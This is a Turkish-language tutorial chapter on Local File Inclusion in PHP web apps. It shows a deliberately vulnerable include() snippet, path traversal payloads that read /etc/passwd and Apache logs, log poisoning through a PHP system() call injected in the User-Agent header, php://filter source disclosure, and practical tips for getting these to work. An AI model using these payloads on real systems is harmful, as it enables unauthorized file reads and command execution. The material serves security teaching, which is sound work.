---
title: "Bölüm 2 - Local File Inclusion (LFI)"
ana-not: "[[00_File_Inclusion_İndeks]]"
tarih: 2026-12-26
aliases:
  - LFI Saldırıları
  - Log Poisoning
  - php filter
tags:
  - siber-guvenlik
  - web
  - file-inclusion
  - lfi
---

# Bölüm 2 - Local File Inclusion (LFI)

> 📚 [İndeks](00_File_Inclusion_%C4%B0ndeks.md) · ⬅️ [Bölüm 1](01_File_Inclusion_Giri%C5%9F.md)

> [!WARNING]
> **Yasal uyarı**
> Payload'ları yalnızca kendi lab ortamında veya izinli hedeflerde dene.

Local File Inclusion (LFI), saldırganların web uygulamalarında yerel dosyaları dahil ederek sunucu üzerinde hassas bilgileri elde etmelerini sağlayan bir güvenlik açığıdır. Bu zafiyet, genellikle kullanıcıdan alınan dosya adı veya yol bilgisi girdilerinin doğrulanmaması veya yetersiz şekilde kontrol edilmesi sonucunda ortaya çıkar.

## LFI Zafiyetinin Temel Prensipleri
LFI zafiyetleri, genellikle aşağıdaki gibi dinamik dosya dahil etme işlemlerinde ortaya çıkar:

```php
<?php
    $file = $_GET['page'];
    include($file);
?>
```

Bu örnekte, `page` parametresi kullanıcıdan alınır ve doğrudan `include` fonksiyonuna aktarılır. Kullanıcı, `page=../../../../etc/passwd` gibi bir değer gönderirse, sunucu üzerindeki `/etc/passwd` dosyasını dahil edebilir. Bu dosya, sistem kullanıcıları hakkında kritik bilgileri içerebilir ve saldırganın sunucuya yetkisiz erişim sağlamasına yardımcı olabilir.

LFI payloadlarında kullanılan `../` ifadesi Linux sistemlerde bir önceki dizini işaret eder. Amacımız `/etc/passwd` dosyasını okumak olsa da web uygulaması verilen yolu kendi çalıştığı dizine (ör. `/var/www/html/project`) göre arar. Dolayısıyla payload'a birçok kez `../` ifadesi eklenerek öncelikle Linux sistemin kök dizinine (`/`) çıkılır, ardından `/etc/passwd` dosyası okunmaya çalışılır.

## LFI Saldırıları ve Senaryoları

### Hassas Dosya Okuma
Saldırganlar, LFI zafiyetini kullanarak sunucu üzerindeki hassas dosyaları okuyabilirler. Örneğin:

* **Linux Sunucular:** `/etc/passwd`, `/etc/hosts`, `/var/log/apache2/access.log`
* **Windows Sunucular:** `C:\Windows\win.ini`, `C:\Windows\System32\drivers\etc\hosts`

### Log Dosyalarına Erişim
Web sunucuları genellikle erişim ve hata günlükleri tutar. Saldırganlar, bu log dosyalarına erişerek önemli bilgiler elde edebilirler.

```
http://example.com/index.php?page=../../../../var/log/apache2/access.log
```

### PHP Kod Enjeksiyonu (Log Poisoning)
LFI zafiyeti, saldırganların zararlı PHP kodlarını çalıştırmasına da olanak tanıyabilir. Örneğin, web sunucusunun erişim loglarına bir PHP kodu eklenmişse, bu kod LFI zafiyeti kullanılarak çalıştırılabilir.

Aşağıda `User-Agent` alanına enjekte edilmiş PHP kodu bulunan bir HTTP isteği bulunuyor.

```http
GET /index.php HTTP/1.1
User-Agent: <?php system('ls'); ?>
```

Bu isteği gönderdikten sonra tarayıcıdan `access.log` dosyasını görüntüleyelim.

```
http://example.com/index.php?page=../../../../var/log/apache2/access.log
```

Bu durumda, zararlı PHP kodu sunucu üzerinde çalıştırılır ve saldırgan sunucu dosya sistemindeki dosyaları listeleyebilir.

**Not:** Bu istek, `User-Agent` başlığının istenen değerle gönderilebilmesi için tarayıcının adres çubuğundan değil Burp Suite veya `curl` gibi bir araçla gönderilir:

```bash
curl -A "<?php system('id'); ?>" http://example.com/
```

Yöntemin çalışması için log dosyasının web sunucusu kullanıcısı (ör. `www-data`) tarafından okunabilir olması gerekir. Ayrıca hatalı yazılmış bir PHP kodu loga kalıcı olarak yazılır; log dosyası her dahil edildiğinde ayrıştırma hatası oluşur ve sonraki denemeler de çalışmaz.

### php://filter ile Dosya Okuma
PHP'nin `php://filter` özelliği, dosya içeriğinin okunması sırasında belirli filtrelerin uygulanmasına olanak tanır. Bir `.php` dosyası `include` ile dahil edildiğinde çalıştırılır; bu nedenle dosyanın kaynak kodu (ör. bir yapılandırma dosyasındaki veritabanı bilgileri) sayfada görünmez, yalnızca çıktısı görünür. `convert.base64-encode` filtresi kullanıldığında dosya içeriği Base64'e çevrilerek dahil edilir; kod çalışmaz, içerik metin olarak sayfaya basılır ve çözülerek okunabilir.

**1. Payload:**

```
php://filter/convert.base64-encode/resource=home.php
http://example.com/index.php?page=php://filter/convert.base64-encode/resource=home.php
```

**2. Çıktı:**

```
PD9waHAKCmVjaG8gImhlbGxvIHdvcmxkIjsKCj8+
```

**3. Base64 Kodunu Çözme:**

```bash
echo 'PD9waHAKCmVjaG8gImhlbGxvIHdvcmxkIjsKCj8+' | base64 --decode
```

**4. Base64 Kodunun Çıktısı:**

```php
<?php

echo "hello world";

?>
```

> [!TIP]
> **Ek not (kaynak metne ait değil)**
> - **`../` sayısı fazla olabilir:** Kök dizinden yukarı çıkılamaz, bu yüzden fazladan `../` yazmak sorun çıkarmaz. Dizin derinliğini bilmiyorsan bol bol yaz.
> - **Log poisoning'de tek tırnak kullan:** Apache loga yazarken çift tırnağı `\"` olarak kaydeder ve PHP kodu bozulur. `system('id')` çalışır, `system("id")` ise loga kalıcı bir ayrıştırma hatası bırakır.
> - **Log her zaman okunamaz:** Debian ve Ubuntu'da Apache logları varsayılan olarak yalnızca `root` ve `adm` grubuna açıktır, `www-data` okuyamaz. Yöntem çalışmıyorsa sebebi çoğunlukla budur.
> - **Kod `.php` uzantısını kendisi ekliyorsa** (`include($file . '.php')`), `php://filter` payload'ında uzantı yazılmaz: `resource=home`

---
> 📚 [İndeks](00_File_Inclusion_%C4%B0ndeks.md) · ⬅️ [Bölüm 1](01_File_Inclusion_Giri%C5%9F.md) · ➡️ [Bölüm 3](03_LFI_Bypass_Y%C3%B6ntemleri.md)
